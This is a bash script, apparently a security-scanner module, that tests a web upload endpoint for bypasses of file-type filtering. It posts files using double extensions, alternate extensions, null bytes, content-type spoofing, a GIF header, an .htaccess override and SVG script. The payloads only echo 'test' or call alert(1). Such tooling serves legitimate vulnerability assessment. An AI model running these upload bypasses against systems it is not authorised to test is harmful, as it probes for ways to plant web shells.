#!/usr/bin/env bash
set -euo pipefail

usage() {
  echo "Usage: $0 <url> <output_dir>"
  echo "  url        - Upload endpoint URL"
  echo "  output_dir - Directory for output files"
  echo ""
  echo "Exit codes:"
  echo "  0 - Success"
  echo "  1 - General error"
  echo "  5 - Fatal error"
  exit 1
}

[ $# -lt 2 ] && usage

TARGET="$1"
OUTPUT_DIR="$2"

mkdir -p "$OUTPUT_DIR"

for tool in curl python3; do
  if ! command -v "$tool" &>/dev/null; then
    echo "[ERROR] Required tool not found: $tool" >&2
    exit 5
  fi
done

if [[ "$TARGET" != http* ]]; then
  TARGET="https://$TARGET"
fi

TIMESTAMP=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
RESULTS_FILE=$(mktemp)
echo "[]" > "$RESULTS_FILE"
TMPDIR_UPLOAD=$(mktemp -d)

echo "[*] Starting file upload bypass check on $TARGET" >&2

test_upload() {
  local filename="$1" content_type="$2" test_name="$3" content="$4"
  local filepath="$TMPDIR_UPLOAD/$filename"
  echo "$content" > "$filepath"

  local http_code body_file
  body_file=$(mktemp)
  http_code=$(curl -sk -m 20 -o "$body_file" -w "%{http_code}" \
    -X POST -F "file=@${filepath};type=${content_type};filename=${filename}" \
    "$TARGET" 2>/dev/null) || http_code="000"

  local body=""
  [ -f "$body_file" ] && body=$(head -c 2000 "$body_file" 2>/dev/null) || true

  local accepted=false
  if [[ "$http_code" =~ ^2 ]]; then
    accepted=true
  fi

  python3 -c "
import json
r={'test':'$test_name','filename':'$filename','content_type':'$content_type',
   'http_code':'$http_code','accepted':$( [ "$accepted" = "true" ] && echo "True" || echo "False"),
   'severity':'high' if $( [ "$accepted" = "true" ] && echo "True" || echo "False") else 'info'}
existing=json.load(open('$RESULTS_FILE'))
existing.append(r)
json.dump(existing,open('$RESULTS_FILE','w'))
"
  rm -f "$body_file"
}

SHELL_CONTENT='<?php echo "test"; ?>'
EICAR='GIF89a; <?php echo "test"; ?>'

# Test 1: Direct PHP upload
test_upload "test.php" "application/x-php" "direct_php" "$SHELL_CONTENT"

# Test 2: Double extension bypass
test_upload "test.php.jpg" "image/jpeg" "double_ext_php_jpg" "$SHELL_CONTENT"

# Test 3: Alternate PHP extension
test_upload "test.phtml" "application/x-php" "alt_ext_phtml" "$SHELL_CONTENT"

# Test 4: .phar extension
test_upload "test.phar" "application/x-php" "alt_ext_phar" "$SHELL_CONTENT"

# Test 5: Content-type bypass (PHP with image content-type)
test_upload "test.php" "image/jpeg" "content_type_bypass" "$SHELL_CONTENT"

# Test 6: Null byte injection
test_upload "test.php%00.jpg" "image/jpeg" "null_byte" "$SHELL_CONTENT"

# Test 7: Case variation
test_upload "test.PhP" "application/x-php" "case_bypass" "$SHELL_CONTENT"

# Test 8: .htaccess upload
test_upload ".htaccess" "text/plain" "htaccess_upload" 'AddType application/x-httpd-php .txt'

# Test 9: SVG with embedded script
test_upload "test.svg" "image/svg+xml" "svg_xss" '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'

# Test 10: GIF header bypass
test_upload "test.php.gif" "image/gif" "gif_header_bypass" "$EICAR"

# Test 11: JSP extension (Java)
test_upload "test.jsp" "application/x-jsp" "direct_jsp" '<% out.println("test"); %>'

# Test 12: ASPX extension (.NET)
test_upload "test.aspx" "application/x-aspx" "direct_aspx" '<%@ Page Language="C#" %>'

# Build final output
python3 - "$RESULTS_FILE" "$OUTPUT_DIR/file_upload_results.json" "$TARGET" "$TIMESTAMP" <<'PYEOF'
import json, sys
results_file, output_file, target, ts = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
with open(results_file) as f:
    results = json.load(f)
accepted = sum(1 for r in results if r.get("accepted"))
output = {"scan_type": "file_upload_check", "target": target, "timestamp": ts,
          "summary": {"total_tests": len(results), "accepted_uploads": accepted,
                       "note": "Accepted upload does not guarantee execution - manual verification needed"},
          "findings": results}
with open(output_file, "w") as f:
    json.dump(output, f, indent=2)
print(f"[*] File upload check complete: {output_file}", file=sys.stderr)
print(f"[*] Accepted uploads: {accepted}/{len(results)}", file=sys.stderr)
PYEOF

rm -rf "$TMPDIR_UPLOAD" "$RESULTS_FILE"
exit 0
